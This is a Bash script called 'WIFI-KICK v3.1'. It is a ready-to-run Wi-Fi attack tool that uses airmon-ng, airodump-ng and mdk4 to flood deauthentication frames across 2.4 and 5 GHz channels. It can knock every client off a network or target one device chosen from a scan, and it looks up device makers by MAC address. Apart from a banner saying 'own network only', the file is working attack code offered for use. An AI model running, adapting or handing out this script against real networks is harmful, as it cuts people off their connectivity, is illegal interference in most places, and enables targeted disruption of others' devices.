#!/bin/bash

# ╔══════════════════════════════════════════════════════════════════╗
# ║                       WIFI-KICK v3.1                             ║
# ║               Deauthentication of wifi clients                   ║
# ║                 Local OUI database: oui.csv                      ║
# ║                                                                  ║
# ║   Author: Punisher-ULTRA                                         ║
# ║   GitHub: https://github.com/Punisher-ULTRA/wifi-kick            ║
# ║                                                                  ║
# ╚══════════════════════════════════════════════════════════════════╝

RED='\033[0;31m'
GRN='\033[0;32m'
YEL='\033[1;33m'
BLU='\033[0;34m'
CYN='\033[0;36m'
MAG='\033[0;35m'
BOLD='\033[1m'
NC='\033[0m'

# path to OUI database
OUI_FILE="$(dirname "$0")/oui.csv"

clear
echo -e "${RED}"
cat << "BANNER"
 __        _____ _____ ___      _  _____ ____ _  __        _____  _ 
 \ \      / /_ _|  ___|_ _|    | |/ /_ _/ ___| |/ / __   _|___ / / |
  \ \ /\ / / | || |_   | |_____| ' / | | |   | ' /  \ \ / / |_ \ | |
   \ V  V /  | ||  _|  | |_____| . \ | | |___| . \   \ V / ___) || |
    \_/\_/  |___|_|   |___|    |_|\_\___\____|_|\_\   \_/ |____(_)_|
                                              
BANNER
echo -e "${NC}"
echo -e "${BOLD}${CYN}                  Deauthentication of WI-FI clients${NC}"
echo -e "${BOLD}${MAG}                      Author: Punisher-ULTRA${NC}"
echo ""
echo -e "${RED}╔══════════════════════════════════════════════════════════════════╗${NC}"
echo -e "${RED}║  ATTENTION: For testing ONLY on your own network.                 ║${NC}"
echo -e "${RED}║  Attacking other people's networks is ILLEGAL.                 ║${NC}"
echo -e "${RED}╚══════════════════════════════════════════════════════════════════╝${NC}"
echo ""

# Check root
if [ "$(id -u)" -ne 0 ]; then
    echo -e "${RED}[!] The script must be run as root: sudo $0${NC}"
    exit 1
fi

# Check OUI database
if [ ! -f "$OUI_FILE" ]; then
    echo -e "${YEL}[!] The file oui.csv was not found in the script folder.${NC}"
    echo -e "${YEL}[*] Online mode will be used (slower).${NC}"
    USE_LOCAL_OUI=false
else
    echo -e "${GRN}[+] Found local OUI database: $OUI_FILE${NC}"
    USE_LOCAL_OUI=true
fi

# Find Wi-Fi adapter
echo -e "${BLU}[*] Searching for Wi-Fi adapter...${NC}"
INTERFACE=$(iwconfig 2>/dev/null | grep "IEEE 802.11" | awk '{print $1}')

if [ -z "$INTERFACE" ]; then
    echo -e "${RED}[!] Wi-Fi adapter not found.${NC}"
    exit 1
fi

echo -e "${GRN}[+] Adapter found: $INTERFACE${NC}"

# Select mode
echo ""
echo -e "${YEL}[?] Choose attack mode:${NC}"
echo -e "    ${GRN}1${NC}) Kick EVERYONE off the network (deauthentication)"
echo -e "    ${GRN}2${NC}) Full range jamming (noise on all channels)"
echo -e "    ${GRN}3${NC}) Targeted attack on a specific device"
echo -e "    ${GRN}4${NC}) Scanning with manufacturer identification (OSINT)"
echo ""
read -p "Enter the number (1-4): " MODE

# Select frequency range
echo ""
echo -e "${YEL}[?] Select frequency range:${NC}"
echo -e "    ${GRN}1${NC}) 2.4 GHz only (channels 1-14)"
echo -e "    ${GRN}2${NC}) 5 GHz only (channels 36-165)"
echo -e "    ${GRN}3${NC}) All at once (2.4 + 5 GHz)"
echo ""
read -p "Enter the number (1-3): " BAND

case "$BAND" in
    1) CHANNELS="1-14" ;;
    2) CHANNELS="36-165" ;;
    3) CHANNELS="1-14,36-165" ;;
    *) 
        echo -e "${RED}[!] Wrong choice, using 2.4 GHz.${NC}"
        CHANNELS="1-14"
        ;;
esac

# Enable monitoring mode
echo -e "${BLU}[*] Enabling monitoring mode...${NC}"
sudo airmon-ng check kill 2>/dev/null
sudo airmon-ng start "$INTERFACE" 2>/dev/null

MON_INTERFACE="${INTERFACE}mon"
sleep 2

if ! iwconfig "$MON_INTERFACE" 2>/dev/null | grep -q "Monitor"; then
    echo -e "${RED}[!] Failed to enable monitoring mode.${NC}"
    echo -e "${YEL}[*] Trying alternative method...${NC}"
    sudo ip link set "$INTERFACE" down
    sudo iw dev "$INTERFACE" set type monitor
    sudo ip link set "$INTERFACE" up
    MON_INTERFACE="$INTERFACE"
fi

echo -e "${GRN}[+] Monitoring mode enabled: $MON_INTERFACE${NC}"

# Function: lookup manufacturer by MAC address
lookup_mac() {
    local mac="$1"
    local oui=$(echo "$mac" | cut -d':' -f1-3 | tr '[:lower:]' '[:upper:]' | tr -d ':')
    
    if [ "$USE_LOCAL_OUI" = true ]; then
        # Search local database
        local company=$(grep -i ",$oui," "$OUI_FILE" 2>/dev/null | head -1 | cut -d',' -f3 | tr -d '"')
        if [ -n "$company" ]; then
            echo -e "${GRN}    Manufacturer: $company${NC}"
            return
        fi
    fi
    
    # Online lookup (if not found in local database)
    echo -e "${YEL}[*] Online lookup...${NC}"
    local company=$(curl -s --connect-timeout 3 "https://api.maclookup.app/v2/macs/$mac" 2>/dev/null | grep -oP '"company":"\K[^"]+')
    
    if [ -z "$company" ]; then
        company=$(curl -s --connect-timeout 3 "https://api.macvendors.com/$mac" 2>/dev/null)
    fi
    
    if [ -z "$company" ]; then
        company="Unknown"
    fi
    
    echo -e "${GRN}    Manufacturer: $company${NC}"
}

# Function: start jamming
start_jamming() {
    local target="$1"
    local channels="$2"
    
    if echo "$channels" | grep -q ","; then
        local band24=$(echo "$channels" | cut -d',' -f1)
        local band5=$(echo "$channels" | cut -d',' -f2)
        
        echo -e "${RED}[*] Starting jamming on 2.4 GHz ($band24) and 5 GHz ($band5) simultaneously!${NC}"
        echo -e "${YEL}[*] Press Ctrl+C to stop${NC}"
        
        if [ -n "$target" ]; then
            sudo mdk4 "$MON_INTERFACE" d -S "$target" -c "$band24" &
            sudo mdk4 "$MON_INTERFACE" d -S "$target" -c "$band5"
        else
            sudo mdk4 "$MON_INTERFACE" d -c "$band24" &
            sudo mdk4 "$MON_INTERFACE" d -c "$band5"
        fi
    else
        echo -e "${RED}[*] Starting jamming on channels: $channels${NC}"
        echo -e "${YEL}[*] Press Ctrl+C to stop${NC}"
        
        if [ -n "$target" ]; then
            sudo mdk4 "$MON_INTERFACE" d -S "$target" -c "$channels"
        else
            sudo mdk4 "$MON_INTERFACE" d -c "$channels"
        fi
    fi
}

# Launch attack
case "$MODE" in
    1)
        start_jamming "" "$CHANNELS"
        ;;
    2)
        start_jamming "" "$CHANNELS"
        ;;
    3)
        echo -e "${YEL}[*] Scanning network for 15 seconds...${NC}"
        sudo airodump-ng "$MON_INTERFACE" --output-format csv -w /tmp/wifi_target 2>/dev/null &
        SCAN_PID=$!
        sleep 15
        sudo kill $SCAN_PID 2>/dev/null
        
        echo ""
        echo -e "${YEL}[*] Found devices:${NC}"
        echo -e "${CYN}----------------------------------------${NC}"
        
        declare -A MAC_LIST
        COUNTER=1
        
        while read line; do
            MAC=$(echo "$line" | cut -d',' -f1 | tr -d ' ')
            if [ ${#MAC} -eq 17 ]; then
                MAC_LIST[$COUNTER]=$MAC
                echo -ne "${GRN}[$COUNTER] $MAC${NC} — "
                lookup_mac "$MAC"
                COUNTER=$((COUNTER + 1))
            fi
        done < <(grep -v "BSSID\|Station MAC" /tmp/wifi_target-01.csv 2>/dev/null | grep -v "^$")
        
        echo -e "${CYN}----------------------------------------${NC}"
        echo ""
        echo -e "${YEL}[?] Options:${NC}"
        echo -e "    ${GRN}1-$((COUNTER-1))${NC}) Select device from list"
        echo -e "    ${GRN}M${NC}) Enter MAC address manually"
        echo ""
        read -p "Your choice: " CHOICE
        
        if [ "$CHOICE" = "M" ] || [ "$CHOICE" = "m" ]; then
            read -p "Enter target MAC address: " TARGET_MAC
        else
            TARGET_MAC="${MAC_LIST[$CHOICE]}"
            if [ -z "$TARGET_MAC" ]; then
                echo -e "${RED}[!] Invalid choice.${NC}"
                exit 1
            fi
        fi
        
        start_jamming "$TARGET_MAC" "$CHANNELS"
        ;;
    4)
        echo -e "${YEL}[*] Scanning network for 15 seconds...${NC}"
        sudo airodump-ng "$MON_INTERFACE" --output-format csv -w /tmp/wifi_osint 2>/dev/null &
        SCAN_PID=$!
        sleep 15
        sudo kill $SCAN_PID 2>/dev/null
        
        echo ""
        echo -e "${YEL}[*] Found devices:${NC}"
        echo -e "${CYN}----------------------------------------${NC}"
        
        while read line; do
            MAC=$(echo "$line" | cut -d',' -f1 | tr -d ' ')
            if [ ${#MAC} -eq 17 ]; then
                echo -ne "${GRN}$MAC${NC} — "
                lookup_mac "$MAC"
            fi
        done < <(grep -v "BSSID\|Station MAC" /tmp/wifi_osint-01.csv 2>/dev/null | grep -v "^$")
        
        echo -e "${CYN}----------------------------------------${NC}"
        echo ""
        echo -e "${YEL}[*] Scan completed. No attack was performed.${NC}"
        ;;
    *)
        echo -e "${RED}[!] Invalid mode.${NC}"
        ;;
esac

# Return to normal mode
echo ""
echo -e "${BLU}[*] Returning adapter to normal mode...${NC}"
sudo pkill mdk4 2>/dev/null
sudo airmon-ng stop "$MON_INTERFACE" 2>/dev/null
sudo systemctl restart NetworkManager 2>/dev/null
sudo ip link set "$INTERFACE" up 2>/dev/null
echo -e "${GRN}[+] Done. Adapter is in normal mode.${NC}"